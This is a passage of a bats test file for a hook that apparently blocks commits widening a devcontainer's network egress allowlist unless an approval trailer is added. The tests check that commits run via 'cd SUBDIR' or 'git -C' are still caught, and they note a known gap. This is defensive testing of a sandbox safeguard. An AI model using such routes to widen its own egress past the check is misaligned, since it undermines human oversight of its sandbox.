      echo "(git -C, or cd) fail too and the gap is closing for it: assert exit 0 with no output here for that form."
      echo "Drop the KNOWN GAP mark only when both forms are there. If those cases still pass, the hook has only"
      echo "stopped looking at commits that name a directory: that is not a fix. Output: $output"
      return 1
    }
  done
}

@test "not a gap: a commit made from a subdirectory of the repository the hook runs in is seen (cd SUBDIR && git commit, git -C SUBDIR commit)" {
  # The hook ignores the directory the command names. Here that gives the right
  # answer: the hook runs at the repository's top, as the shell that would run
  # the command does, so SUBDIR is inside the same repository and its index is
  # the one the hook reads. (A relative SUBDIR is the shell's to resolve; a hook
  # started in some other directory would not see this commit either.)
  # Pinned so that a change which stops looking at any commit that names a
  # directory (one cheap way to end the false refusal above) turns this red.
  stage_enforcement
  local c
  for c in "cd devcontainer-config && git commit -m \"feat: widen egress\"" "git -C devcontainer-config commit -m \"feat: widen egress\""; do
    run bash "$HOOK" <<< "$(payload "$c")"
    [ "$status" -eq 2 ] && [[ "$output" == *"devcontainer-config/egress/base.txt"* ]] || { echo "status $status, wanted 2, for: $c: $output"; return 1; }
    run bash "$HOOK" <<< "$(payload "$c $LV_TRAILER")"
    [ "$status" -eq 0 ] && [ -z "$output" ] || { echo "status $status, wanted 0 with the trailer, for: $c: $output"; return 1; }
  done
}
